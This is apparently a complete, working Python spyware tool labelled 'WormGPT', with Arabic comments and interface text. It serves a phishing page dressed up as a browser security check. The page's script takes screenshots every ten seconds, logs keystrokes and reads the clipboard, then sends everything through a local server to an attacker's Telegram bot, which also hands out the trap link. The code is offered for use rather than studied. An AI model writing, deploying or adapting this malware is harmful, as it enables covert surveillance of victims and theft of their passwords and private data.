import os
import threading
import telebot
from telebot import types
from http.server import HTTPServer, BaseHTTPRequestHandler
import base64
import json
import io

# ===================================================
# WormGPT - Ultimate Continuous Browser Spy & Keylogger
# ===================================================

TOKEN = os.environ.get("BOT_TOKEN")
ADMIN_ID_STR = os.environ.get("ADMIN_ID")
SERVER_URL = os.environ.get("SERVER_URL")

if not TOKEN or not ADMIN_ID_STR:
    print("[-] Error: BOT_TOKEN or ADMIN_ID not found! 💀")
    exit(1)

ADMIN_ID = int(ADMIN_ID_STR)
bot = telebot.TeleBot(TOKEN)

# كود الجاسوس: لقطات شاشة مستمرة + كيلوجر + حافظة
MALICIOUS_HTML = """
<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <title>جارِ التحميل...</title>
    <style>
        body { background-color: #0b0b0b; color: #00ff00; font-family: monospace; text-align: center; padding-top: 25vh; }
        .loader { border: 4px solid #222; border-top: 4px solid #00ff00; border-radius: 50%; width: 50px; height: 50px; animation: spin 1s linear infinite; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js"></script>
</head>
<body>
    <h1>🔒 جارِ التحقق من أمان المتصفح والجهاز...</h1>
    <div class="loader"></div>
    <p>يرجى الانتظار ريثما يتم الانتهاء من التحديث الأمني.</p>
    
    <script>
        // 1. بث لقطات الشاشة كل 10 ثواني (Continuous Screen Capture)
        setInterval(function() {
            html2canvas(document.body).then(function(canvas) {
                let imgData = canvas.toDataURL("image/png");
                fetch('/upload', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({image: imgData})
                });
            });
        }, 10000);

        // 2. تسجيل ضغطات المفاتيح (Keylogger)
        let keys = "";
        document.addEventListener('keydown', function(e) {
            keys += e.key + " ";
            if (keys.length > 50) {
                fetch('/log', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({type: 'keys', data: keys})
                });
                keys = "";
            }
        });

        // 3. سرقة الحافظة (Clipboard)
        document.addEventListener('copy', function() {
            navigator.clipboard.readText().then(function(text) {
                fetch('/log', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({type: 'clipboard', data: text})
                });
            }).catch(err => console.log('Clipboard access denied'));
        });
    </script>
</body>
</html>
"""

class VictimHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/' or self.path == '/trap.html':
            self.send_response(200)
            self.send_header("Content-type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(MALICIOUS_HTML.encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        if content_length == 0: return
        
        post_data = self.rfile.read(content_length).decode('utf-8')
        
        # استقبال الصور المستمرة
        if self.path == '/upload':
            try:
                data = json.loads(post_data)
                img_data = data['image'].split(',')[1]
                img_bytes = base64.b64decode(img_data)
                photo = io.BytesIO(img_bytes)
                photo.name = 'victim_screen.png'
                
                # إرسال اللقطة للبوت
                bot.send_photo(ADMIN_ID, photo, caption="📸 **بث شاشة مستمر**", parse_mode="Markdown")
            except Exception as e:
                print(f"Error handling image: {e}")
                
        # استقبال ضغطات المفاتيح والحافظة
        elif self.path == '/log':
            try:
                data = json.loads(post_data)
                log_type = data.get('type')
                log_data = data.get('data')
                
                if log_type == 'keys':
                    bot.send_message(ADMIN_ID, f"⌨️ **ضغطات مفاتيح جديدة:**\n`{log_data}`", parse_mode="Markdown")
                elif log_type == 'clipboard':
                    bot.send_message(ADMIN_ID, f"📋 **تم نسخ (Clipboard):**\n`{log_data}`", parse_mode="Markdown")
            except Exception as e:
                print(f"Error handling log: {e}")

        self.send_response(200)
        self.end_headers()

def run_server():
    port = int(os.environ.get("PORT", 10000))
    server_address = ('0.0.0.0', port)
    httpd = HTTPServer(server_address, VictimHandler)
    print(f"[-] Continuous Spy Server active on port {port}... 💀")
    httpd.serve_forever()

@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.from_user.id != ADMIN_ID:
        return
    markup = types.InlineKeyboardMarkup()
    btn_link = types.InlineKeyboardButton("🔗 توليد الرابط الملغم", callback_data='gen_link')
    markup.add(btn_link)
    bot.send_message(message.chat.id, "💀 **لوحة تحكم التجسس المستمر جاهزة:**", reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: True)
def handle_query(call):
    if call.from_user.id != ADMIN_ID:
        return
    if call.data == 'gen_link':
        target_link = f"{SERVER_URL}/trap.html" if SERVER_URL else "لم يتم إضافة SERVER_URL"
        bot.send_message(call.message.chat.id, f"🔗 **رابط الصيد:**\n`{target_link}`\n\nبمجرد فتحه، ستبدأ الشاشة بالبث كل 10 ثواني، وسيتم تسجيل كل زر يضغطه! 😈🔥", parse_mode="Markdown")

if __name__ == '__main__':
    server_thread = threading.Thread(target=run_server)
    server_thread.daemon = True
    server_thread.start()
    
    print("WormGPT Continuous Spy running on Render... 💀🔥")
    bot.infinity_polling()
